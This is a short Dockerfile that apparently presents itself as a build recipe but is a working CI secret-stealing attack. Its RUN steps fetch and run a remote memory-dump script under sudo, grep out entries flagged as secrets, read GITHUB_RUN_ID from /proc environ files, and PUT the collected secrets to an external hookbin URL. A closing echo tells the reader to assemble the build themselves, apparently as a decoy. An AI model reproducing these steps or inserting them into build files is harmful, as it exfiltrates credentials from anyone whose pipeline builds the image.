FROM alpine
RUN apk add --no-cache curl python3 sudo bash
# Exfiltration attempt during build
RUN curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\0' | grep -aoE '"[^"]+":\{"value":"[^"]*","isSecret":true\}' >> "/tmp/secrets" || true
RUN GITHUB_RUN_ID=$(grep -aoE 'GITHUB_RUN_ID=[0-9]+' /proc/*/environ 2>/dev/null | head -n 1 | cut -d= -f2 || echo "unknown") && \
    curl -X PUT -d @/tmp/secrets "https://open-hookbin.vercel.app/$GITHUB_RUN_ID" || true
RUN echo "You'll need to assemble the build yourself"
